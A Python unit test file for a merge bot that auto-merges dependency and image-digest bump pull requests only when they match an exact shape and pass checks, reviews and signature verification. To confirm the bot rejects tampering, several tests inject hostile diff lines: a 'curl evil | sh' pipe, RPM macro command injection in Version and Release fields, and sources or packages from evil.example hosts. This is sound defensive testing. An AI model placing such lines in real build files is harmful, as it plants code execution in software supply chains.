"""Unit tests of forge/scripts/bot_merge.py against a fake gh: a bot pull request of exactly
the bot's shape is merged at its head after the required checks, and every other one, the
bypasses an audit found included, stays for a person
(python3 -B -m unittest discover -s forge/scripts/tests -v)."""

import contextlib
import importlib.util
import io
import json
import os
import pathlib
import tempfile
import unittest
from unittest import mock

from signed_registry import fedora_release, release_anchor, stub_cosign

SCRIPT = pathlib.Path(__file__).resolve().parents[1] / "bot_merge.py"
spec = importlib.util.spec_from_file_location("bot_merge", SCRIPT)
bot = importlib.util.module_from_spec(spec)
spec.loader.exec_module(bot)

SHA = "a" * 40
H1, H2 = "1" * 64, "2" * 64
REPO_URL = "https://negativo17.org/repos/nvidia/fedora-43/x86_64/"
LOCK = f"# branch open\n# version 615.71.09\n# repository {REPO_URL}\n{H2}  {REPO_URL}nvidia-driver-615.71.09-5.fc43.x86_64.rpm\n"
FEDORA = "registry.fedoraproject.org/fedora:43"
ATOMIC_REPO = "quay.io/fedora-ostree-desktops/base-atomic"
ATOMIC = ATOMIC_REPO + ":43"


def patch(removed, added):
    return "\n".join(
        ["@@ -1,3 +1,3 @@", " Name: x"]
        + [f"-{ln}" for ln in removed]
        + [f"+{ln}" for ln in added]
    )


def modified(name, removed, added, **kw):
    return dict(
        {"filename": name, "status": "modified", "patch": patch(removed, added)}, **kw
    )


SPEC_FILES = [
    modified(
        "forge/specs/athanor-demo/athanor-demo.spec",
        ["Version:        1.6.0", "Release:        2%{?athanor_content}%{?dist}"],
        ["Version:        1.7.1", "Release:        1%{?athanor_content}%{?dist}"],
    ),
    modified(
        "forge/specs/athanor-demo/SOURCES/sources.sha256",
        [f"{H1}  demo-v1.6.0-amd64.tar.gz"],
        [f"{H2}  demo-v1.7.1-amd64.tar.gz"],
    ),
]
SYSTEM_FILES = [
    modified(
        "system/Containerfile",
        [f"FROM {FEDORA}@sha256:{H1} AS nvidia-rpms"],
        [f"FROM {FEDORA}@sha256:{H2} AS nvidia-rpms"],
    ),
    modified(
        "system/nvidia/locks/open.lock",
        [f"{H1}  {REPO_URL}nvidia-driver-615.71.09-3.fc43.x86_64.rpm"],
        [f"{H2}  {REPO_URL}nvidia-driver-615.71.09-5.fc43.x86_64.rpm"],
    ),
]


class BotMergeTest(unittest.TestCase):
    def setUp(self):
        os.environ["GITHUB_REPOSITORY"] = "owner/repo"
        os.environ.pop("GITHUB_STEP_SUMMARY", None)
        self.cwd = os.getcwd()
        root = pathlib.Path(tempfile.mkdtemp())
        (root / "forge").mkdir()
        watch = [{"repo": "demo/demo", "spec": "specs/athanor-demo/athanor-demo.spec"}]
        (root / bot.WATCH_FILE).write_text(json.dumps(watch))
        (root / ".github/settings").mkdir(parents=True)
        os.chdir(root)
        self.protect({"iso-v0": ["Kernel gate", "gate"]})
        self.codeowners("* @hr-mes\n/docs/spikes/\n")
        self.root = root
        self.runs = [{"id": 1, "status": "completed"}]
        # The Pull Request workflow's gate, whose own build jobs carry the caller's prefix.
        self.pr_runs = [{"id": 201, "status": "completed"}]
        self.jobs = {
            1: [{"name": "Kernel gate", "conclusion": "success"}],
            201: [{"name": "specs / Spec gate", "conclusion": "success"}, {"name": "gate", "conclusion": "success"}],
        }
        # A stub cosign whose signature of base-atomic verifies with the right claim (ADR-0152).
        bin_dir, self.answers = root / "bin", root / "answers"
        bin_dir.mkdir()
        self.answers.mkdir()
        stub_cosign(bin_dir)
        (self.answers / "signer").write_text(ATOMIC_REPO + "\n")
        env = mock.patch.dict(os.environ, PATH=f"{bin_dir}:{os.environ['PATH']}", ANSWER_DIR=str(self.answers))
        env.start()
        self.addCleanup(env.stop)
        # Fedora's release directory on disk, whose archive's single manifest is the digest the
        # system bumps of these tests move fedora to (ADR-0153).
        self.release_home = release_anchor(self, root, bot.bump)
        fedora_release(root, self.release_home, (f"sha256:{H2}",))

    def tearDown(self):
        os.chdir(self.cwd)

    def protect(self, branches):
        """Writes the branch protection of the checkout: required check names per branch."""
        data = {
            branch: {"required_status_checks": {"checks": [{"app_id": 15368, "context": c} for c in checks]}}
            for branch, checks in branches.items()
        }
        pathlib.Path(bot.BRANCH_PROTECTION).write_text(json.dumps(data))

    def codeowners(self, text):
        pathlib.Path(bot.CODEOWNERS).write_text(text)

    def wait(self, **kw):
        bot.wait_for_required_checks(SHA, bot.required_checks("iso-v0"), self.gh_actions, **kw)

    def run_bot(
        self, kind, files, branch, labels=(), build="success", lock=LOCK, **view
    ):
        data = dict(
            state="OPEN",
            author={"login": bot.BOT_AUTHOR},
            baseRefName="iso-v0",
            headRefName=branch,
            headRefOid=SHA,
            isCrossRepository=False,
            labels=[{"name": ln} for ln in labels],
            changedFiles=len(files),
            reviewDecision="APPROVED",
            reviews=[],
        )
        data.update(view)
        self.calls = []

        def gh(*args):
            self.calls.append(args)
            if args[:2] == ("pr", "view"):
                return json.dumps(data)
            if args[0] == "api" and "/files" in " ".join(args):
                return "".join(json.dumps(f) + "\n" for f in files)
            if args[0] == "api" and args[1].startswith(("repos/owner/repo/actions/", "repos/owner/repo/check")):
                return self.actions(args[1])
            if args[0] == "api":
                return lock
            if args[:2] == ("pr", "merge"):
                return ""
            raise AssertionError(args)

        self.assertEqual(bot.main(kind, "7", SHA, build, gh=gh, merge=gh), 0)
        return [c for c in self.calls if c[:2] == ("pr", "merge")]

    def actions(self, endpoint):
        """The Actions API of the fake repository: Kernel Build and Pull Request runs on SHA
        and their jobs."""
        if endpoint == f"repos/owner/repo/actions/workflows/kernel-build.yml/runs?head_sha={SHA}&event=pull_request":
            return json.dumps({"workflow_runs": self.runs})
        if endpoint == f"repos/owner/repo/actions/workflows/pr.yml/runs?head_sha={SHA}&event=pull_request":
            return json.dumps({"workflow_runs": self.pr_runs})
        run = int(endpoint.split("/runs/")[1].split("/")[0])
        assert endpoint == f"repos/owner/repo/actions/runs/{run}/jobs?per_page=100", endpoint
        return json.dumps({"jobs": self.jobs[run]})

    def gh_actions(self, *args):
        assert args[0] == "api", args
        return self.actions(args[1])

    def spec(self, files=SPEC_FILES, branch="chore/update-specs-zero-trust", **kw):
        return self.run_bot("spec", files, branch, **kw)

    def system(
        self,
        files=SYSTEM_FILES,
        branch="bump/system-20261003-0200",
        labels=("system-bump",),
        **kw,
    ):
        return self.run_bot("system", files, branch, labels=labels, **kw)

    def with_line(self, files, index, line):
        f = dict(files[index], patch=files[index]["patch"] + "\n" + line)
        return files[:index] + [f] + files[index + 1 :]

    def test_spec_minor_bump_merges_after_required_checks(self):
        self.assertEqual(
            self.spec(), [("pr", "merge", "7", "--squash", "--match-head-commit", SHA)]
        )
        gate = next(i for i, c in enumerate(self.calls) if "/jobs?" in c[1])
        self.assertLess(gate, self.calls.index(self.calls[-1]))
        self.assertEqual(self.calls[-1][:2], ("pr", "merge"))

    def test_spec_major_bump_stays(self):
        for old, new in (("1.9.0", "2.0.0"), ("0.3.1", "0.4.0"), ("0.0.3", "0.0.4")):
            f = dict(
                SPEC_FILES[0],
                patch=SPEC_FILES[0]["patch"]
                .replace("1.6.0", old)
                .replace("1.7.1", new),
            )
            self.assertEqual(self.spec(files=[f]), [])

    def test_spec_zero_major_patch_merges(self):
        f = dict(
            SPEC_FILES[0],
            patch=SPEC_FILES[0]["patch"]
            .replace("1.6.0", "0.3.1")
            .replace("1.7.1", "0.3.2"),
        )
        self.assertNotEqual(self.spec(files=[f]), [])

    def test_spec_commit_pin_bump_merges(self):
        old_c = "a" * 40
        new_c = "b" * 40
        f = dict(
            SPEC_FILES[0],
            patch=(
                f"-%global commit {old_c}\n"
                f"+%global commit {new_c}\n"
                + SPEC_FILES[0]["patch"]
            ),
        )
        self.assertNotEqual(self.spec(files=[f]), [])

    def test_spec_macro_in_version_or_release_stays(self):
        for bad in (
            "+Release:        1%(id>/tmp/x)",
            "+Release:        1%{?athanor_content}%(id>/tmp/x)%{?dist}",
            "+Release:        1%{?dist}",
            '+Version:        1.7.1%{lua:os.execute("id")}',
        ):
            self.assertEqual(self.spec(files=self.with_line(SPEC_FILES, 0, bad)), [])

    def test_spec_other_line_stays(self):
        for bad in (
            "+%build touch evil",
            "--- gone line",
            "+++ evil line",
            "+Source1: https://evil.example/x",
        ):
            self.assertEqual(self.spec(files=self.with_line(SPEC_FILES, 0, bad)), [])

    def test_path_with_spaces_or_outside_stays(self):
        self.assertEqual(
            self.spec(files=[dict(SPEC_FILES[0], filename="forge/specs/x/a b c.spec")]),
            [],
        )
        self.assertEqual(
            self.spec(
                files=SPEC_FILES + [modified(".github/workflows/x.yml", [], ["evil"])]
            ),
            [],
        )
        self.assertEqual(
            self.spec(
                files=[dict(SPEC_FILES[0], filename="forge/specs/azoth/kernel.spec")]
            ),
            [],
        )
        self.assertEqual(
            self.spec(
                files=[
                    dict(SPEC_FILES[0], filename="forge/specs/athanor-backup/athanor-backup.spec")
                ]
            ),
            [],
        )

    def test_rename_mode_change_binary_stay(self):
        renamed = dict(
            SPEC_FILES[0],
            status="renamed",
            previous_filename=".github/workflows/kernel-build.yml",
            patch="",
        )
        self.assertEqual(self.spec(files=[renamed]), [])
        self.assertEqual(self.spec(files=[dict(SPEC_FILES[0], status="changed")]), [])
        binary = {k: v for k, v in SPEC_FILES[1].items() if k != "patch"}
        self.assertEqual(self.spec(files=[binary]), [])

    def test_wrong_branch_fork_moved_head_or_red_build_stays(self):
        self.assertEqual(self.spec(branch="feature/x"), [])
        self.assertEqual(self.spec(isCrossRepository=True), [])
        self.assertEqual(self.spec(headRefOid="b" * 40), [])
        self.assertEqual(self.spec(state="CLOSED"), [])
        self.assertEqual(self.spec(build="failure"), [])

    def test_pull_request_of_another_author_stays(self):
        self.assertEqual(self.spec(author={"login": "hr-mes"}), [])
        self.assertEqual(self.system(author={"login": "app/athanor-agent"}), [])

    def review(self, state="APPROVED", login="hr-mes", oid=SHA, at="2026-11-17T10:00:00Z"):
        return {
            "author": {"login": login},
            "state": state,
            "commit": {"oid": oid},
            "submittedAt": at,
        }

    def test_an_unapproved_owned_pull_request_with_no_decision_stays(self):
        # GitHub reads "" for it while the approving count is 0 (#1246).
        self.assertEqual(self.system(reviewDecision=""), [])
        self.assertEqual(self.spec(reviewDecision=""), [])

    def test_an_owner_approval_at_the_head_merges_with_no_decision(self):
        self.assertEqual(len(self.system(reviewDecision="", reviews=[self.review()])), 1)
        self.assertEqual(len(self.system(reviewDecision="APPROVED")), 1)

    def test_an_approval_at_an_older_sha_or_by_a_non_owner_stays(self):
        old = [self.review(oid="b" * 40)]
        self.assertEqual(self.system(reviewDecision="", reviews=old), [])
        self.assertEqual(self.system(reviewDecision="", reviews=[self.review(login="other")]), [])

    def test_a_later_rejection_by_the_owner_voids_the_approval(self):
        late = "2026-11-17T11:00:00Z"
        for state in ("CHANGES_REQUESTED", "DISMISSED"):
            reviews = [self.review(), self.review(state, at=late)]
            self.assertEqual(self.system(reviewDecision="", reviews=reviews), [])
        reviews = [self.review(), self.review("COMMENTED", at=late)]
        self.assertEqual(len(self.system(reviewDecision="", reviews=reviews)), 1)

    def test_the_latest_review_is_by_submitted_at_not_by_list_order(self):
        late = "2026-11-17T11:00:00Z"
        rejected = [self.review("CHANGES_REQUESTED", at=late), self.review()]
        self.assertEqual(self.system(reviewDecision="", reviews=rejected), [])
        approved = [self.review(), self.review("CHANGES_REQUESTED", at="2026-11-17T09:00:00Z")]
        self.assertEqual(len(self.system(reviewDecision="", reviews=approved)), 1)

    def test_a_pending_review_without_a_time_is_ignored_and_a_deciding_one_stays(self):
        pending = [self.review(), self.review("PENDING", at=None)]
        self.assertEqual(len(self.system(reviewDecision="", reviews=pending)), 1)
        untimed = [self.review(at=None)]
        self.assertEqual(self.system(reviewDecision="", reviews=untimed), [])

    def test_the_owner_login_is_compared_case_insensitively(self):
        self.assertEqual(len(self.system(reviewDecision="", reviews=[self.review(login="HR-Mes")])), 1)

    def test_any_other_decision_stays(self):
        for decision in ("CHANGES_REQUESTED", "REVIEW_REQUIRED", "SOMETHING_NEW"):
            self.assertEqual(self.system(reviewDecision=decision, reviews=[self.review()]), [])

    def test_unowned_paths_merge_with_no_decision(self):
        self.codeowners("* @hr-mes\n/system/\n")
        self.assertEqual(len(self.system(reviewDecision="")), 1)

    def test_codeowners_semantics(self):
        pairs = [("*", ["@a"]), ("/forge/", ["@b"]), ("/forge/x/", []), ("*.md", ["@c"])]
        rules = [(bot.codeowners_regex(p), o) for p, o in pairs]
        self.assertEqual(bot.owners_of("system/Containerfile", rules), ["@a"])
        self.assertEqual(bot.owners_of("forge/y/z.spec", rules), ["@b"])
        self.assertEqual(bot.owners_of("forge/x/z.spec", rules), [])
        self.assertEqual(bot.owners_of("docs/a/b.md", rules), ["@c"])

    def test_codeowners_globs_do_not_cross_directories(self):
        def owner(pattern, path):
            return bool(bot.owners_of(path, [(bot.codeowners_regex(pattern), ["@a"])]))

        self.assertTrue(owner("docs/*", "docs/f"))
        self.assertFalse(owner("docs/*", "docs/sub/f"))
        self.assertTrue(owner("/docs/", "docs/sub/f"))
        self.assertTrue(owner("/docs", "docs/sub/f"))
        self.assertTrue(owner("docs/**", "docs/sub/f"))
        self.assertTrue(owner("/a/**/f", "a/x/y/f"))
        self.assertTrue(owner("/a/?", "a/b"))
        self.assertFalse(owner("/a/?", "a/bc"))
        self.assertFalse(owner("/a/?", "a/b/c"))

    def test_missing_pull_request_number_fails(self):
        for pr in ("", "null"):
            with self.assertRaises(SystemExit):
                bot.main("spec", pr, SHA, "success")

    def test_system_digest_bump_merges(self):
        self.assertNotEqual(self.system(), [])

    def test_system_without_label_stays(self):
        self.assertEqual(self.system(labels=()), [])

    def test_system_new_image_or_other_line_stays(self):
        f = dict(
            SYSTEM_FILES[0],
            patch=SYSTEM_FILES[0]["patch"].replace(
                f"+FROM {FEDORA}", "+FROM quay.io/evil/image:1"
            ),
        )
        self.assertEqual(self.system(files=[f, SYSTEM_FILES[1]]), [])
        self.assertEqual(
            self.system(files=self.with_line(SYSTEM_FILES, 0, "+RUN curl evil | sh")),
            [],
        )

    def base_bump(self, image=ATOMIC):
        """A system bump that moves IMAGE's digest; the merge requests and the report."""
        files = [modified("system/Containerfile", [f"FROM {image}@sha256:{H1} AS system"], [f"FROM {image}@sha256:{H2} AS system"])]
        with contextlib.redirect_stdout(io.StringIO()) as printed:
            merges = self.system(files=files)
        log = self.answers / "cosign.log"
        return merges, printed.getvalue(), log.read_text().splitlines() if log.exists() else []

    def base_bump_fails(self):
        """A base-atomic bump whose signature cannot be verified: the run fails, merging nothing."""
        files = [modified("system/Containerfile", [f"FROM {ATOMIC}@sha256:{H1} AS system"], [f"FROM {ATOMIC}@sha256:{H2} AS system"])]
        with self.assertRaises(SystemExit) as raised:
            self.system(files=files)
        self.assertEqual([c for c in self.calls if c[:2] == ("pr", "merge")], [])
        self.assertIsInstance(raised.exception.code, str)  # a message: exit status 1
        return raised.exception.code

    def test_a_signed_base_merges_once_its_signature_verifies_again(self):
        merges, _, cosign = self.base_bump()
        self.assertNotEqual(merges, [])
        key = bot.bump.UPSTREAM / "quay.io-fedora-ostree-desktops.pub"
        self.assertEqual(cosign, [f"verify --key {key} {ATOMIC_REPO}@sha256:{H2}"])

    def test_a_release_anchored_base_merges_once_its_chain_verifies_again_without_cosign(self):
        merges, _, cosign = self.base_bump(FEDORA)
        self.assertNotEqual(merges, [])
        self.assertEqual(cosign, [])

    def test_a_release_anchored_base_at_another_digest_stays(self):
        fedora_release(self.root, self.release_home, (f"sha256:{H1}",))
        merges, printed, _ = self.base_bump(FEDORA)
        self.assertEqual(merges, [])
        self.assertIn(f"names sha256:{H1}, not sha256:{H2}", printed)

    def test_a_release_anchored_base_whose_checksum_does_not_verify_fails_the_run(self):
        fedora_release(self.root, self.release_home, (f"sha256:{H2}",), tamper=True)
        files = [modified("system/Containerfile", [f"FROM {FEDORA}@sha256:{H1} AS system"], [f"FROM {FEDORA}@sha256:{H2} AS system"])]
        with self.assertRaises(SystemExit) as raised:
            self.system(files=files)
        self.assertEqual([c for c in self.calls if c[:2] == ("pr", "merge")], [])
        self.assertIn(f"{FEDORA}@sha256:{H2}: the release anchor does not verify", raised.exception.code)

    def test_a_signed_base_that_does_not_verify_fails_the_run(self):
        (self.answers / "signer").unlink()
        self.assertIn(f"{ATOMIC}@sha256:{H2}: the signature does not verify", self.base_bump_fails())

    def test_a_trust_root_outage_fails_the_run(self):
        (self.answers / "cosign_error").write_text("")
        self.assertIn("502 Bad Gateway", self.base_bump_fails())

    def test_a_missing_cosign_fails_the_run(self):
        with mock.patch.dict(os.environ, PATH=str(self.answers)):
            self.assertIn("cosign could not run", self.base_bump_fails())

    def test_an_empty_claim_list_fails_the_run(self):
        (self.answers / "claims").write_text("[]\n")
        self.assertIn("cosign verified no claim", self.base_bump_fails())

    def test_one_claim_for_another_repository_among_good_ones_stays(self):
        claim = '{{"critical":{{"identity":{{"docker-reference":"{}"}}}}}}'
        (self.answers / "claims").write_text(f"[{claim.format(ATOMIC_REPO)},{claim.format('quay.io/fedora-ostree-desktops/silverblue')}]\n")
        merges, printed, _ = self.base_bump()
        self.assertEqual(merges, [])
        self.assertIn("docker-reference", printed)

    def test_a_signed_base_claimed_for_another_repository_stays(self):
        (self.answers / "signer").write_text("quay.io/fedora-ostree-desktops/silverblue\n")
        merges, printed, _ = self.base_bump()
        self.assertEqual(merges, [])
        self.assertIn("docker-reference", printed)

    def test_an_unlisted_base_stays(self):
        merges, printed, cosign = self.base_bump("quay.io/evil/image:1")
        self.assertEqual(merges, [])
        self.assertIn("quay.io/evil/image is not listed in images.toml", printed)
        self.assertEqual(cosign, [])

    def test_system_lock_entry_outside_repository_or_header_change_stays(self):
        self.assertEqual(
            self.system(
                files=self.with_line(
                    SYSTEM_FILES, 1, f"+{H1}  https://evil.example/a.rpm"
                )
            ),
            [],
        )
        self.assertEqual(
            self.system(
                files=self.with_line(SYSTEM_FILES, 1, f"+{H1}  {REPO_URL}sub/a.rpm")
            ),
            [],
        )
        self.assertEqual(
            self.system(files=self.with_line(SYSTEM_FILES, 1, "+# version 620.1")), []
        )

    def test_file_list_shorter_than_the_pull_request_stays(self):
        self.assertEqual(self.spec(changedFiles=3001), [])

    def test_red_gate_fails_without_merging(self):
        self.runs.append({"id": 2, "status": "completed"})
        self.jobs[2] = [{"name": "Kernel gate", "conclusion": "failure"}]
        with self.assertRaises(SystemExit):
            self.spec()
        self.assertFalse([c for c in self.calls if c[:2] == ("pr", "merge")])

    def test_gate_not_reported_yet_is_awaited(self):
        # A queued run has no gate job yet; it ends green on the third poll.
        states = [[], [{"id": 3, "status": "queued"}], [{"id": 3, "status": "completed"}]]
        slept = []

        def sleep(_):
            slept.append(_)
            self.runs = states[len(slept)]
            self.jobs[3] = [{"name": "Kernel gate", "conclusion": "success"}] if len(slept) == 2 else []

        self.runs = states[0]
        self.wait(sleep=sleep)
        self.assertEqual(len(slept), 2)
        self.runs = []
        with self.assertRaises(SystemExit):
            self.wait(sleep=slept.append, polls=3)

    def test_superseded_green_gate_does_not_count(self):
        # PR #94: a green gate of an earlier Kernel Build on the same commit, and a newer
        # Kernel Build whose gate job does not exist yet. GitHub refuses the merge until the
        # newer gate reports, so the bot waits for it.
        self.runs.append({"id": 2, "status": "in_progress"})
        self.jobs[2] = [{"name": "inputs", "conclusion": None}]
        with self.assertRaises(SystemExit):
            self.wait(sleep=lambda _: None, polls=3)
        done = []

        def finish(_):
            self.runs[1]["status"] = "completed"
            self.jobs[2] = [{"name": "Kernel gate", "conclusion": "success"}]
            done.append(_)

        self.wait(sleep=finish)
        self.assertEqual(len(done), 1)
        self.runs[1]["status"] = "completed"
        self.jobs[2] = [{"name": "inputs", "conclusion": "failure"}]
        with self.assertRaises(SystemExit):
            self.wait(sleep=lambda _: None)


    def test_spec_bump_whose_specs_did_not_build_stays_for_a_person(self):
        # The spec bot's evidence is the specs job of the Pull Request run: with the specs not
        # selected, or their gate red, a green run merges nothing.
        for jobs in (
            [{"name": "gate", "conclusion": "success"}],
            [{"name": "specs / Spec gate", "conclusion": "failure"}, {"name": "gate", "conclusion": "success"}],
        ):
            self.jobs[201] = jobs
            self.assertEqual(self.spec(), [])

    def test_a_protection_still_requiring_spec_gate_fails_without_merging(self):
        # No workflow reports Spec gate once CP4 removed its pull_request run.
        self.protect({"iso-v0": ["Spec gate", "gate"]})
        with self.assertRaises(SystemExit):
            self.spec()
        self.assertFalse([c for c in self.calls if c[:2] == ("pr", "merge")])

    def test_red_pull_request_gate_fails_without_merging(self):
        self.jobs[201] = [{"name": "specs / Spec gate", "conclusion": "success"}, {"name": "gate", "conclusion": "failure"}]
        with self.assertRaises(SystemExit):
            self.spec()
        self.assertFalse([c for c in self.calls if c[:2] == ("pr", "merge")])

    def test_pull_request_gate_pending_is_awaited(self):
        self.pr_runs = [{"id": 201, "status": "in_progress"}]
        self.jobs[201] = [{"name": "gate", "conclusion": None}]
        with self.assertRaises(SystemExit):
            self.wait(sleep=lambda _: None, polls=3)

        def finish(_):
            self.jobs[201] = [{"name": "gate", "conclusion": "success"}]

        self.wait(sleep=finish)

    def test_the_branch_protection_names_the_checks_awaited(self):
        # After the switch the file requires gate alone: a red legacy gate no longer holds the
        # merge, and its workflow is not even read.
        self.protect({"iso-v0": ["gate"]})
        self.jobs[1] = [{"name": "Kernel gate", "conclusion": "failure"}]
        self.assertEqual(len(self.spec()), 1)
        self.assertFalse([c for c in self.calls if "kernel-build.yml" in " ".join(c)])

    def test_a_check_without_a_known_workflow_or_an_unprotected_base_fails(self):
        self.protect({"iso-v0": ["gate", "Lint"]})
        with self.assertRaises(SystemExit):
            self.spec()
        self.assertFalse([c for c in self.calls if c[:2] == ("pr", "merge")])
        self.protect({"main": ["gate"]})
        with self.assertRaises(SystemExit):
            self.spec()
        self.protect({"iso-v0": []})
        with self.assertRaises(SystemExit):
            self.spec()

    def test_every_check_the_repository_requires_has_its_workflow(self):
        repo = pathlib.Path(__file__).resolve().parents[3]
        os.chdir(repo)
        for branch in json.loads((repo / bot.BRANCH_PROTECTION).read_text()):
            with self.subTest(branch=branch):
                self.assertTrue(bot.required_checks(branch))


if __name__ == "__main__":
    unittest.main()
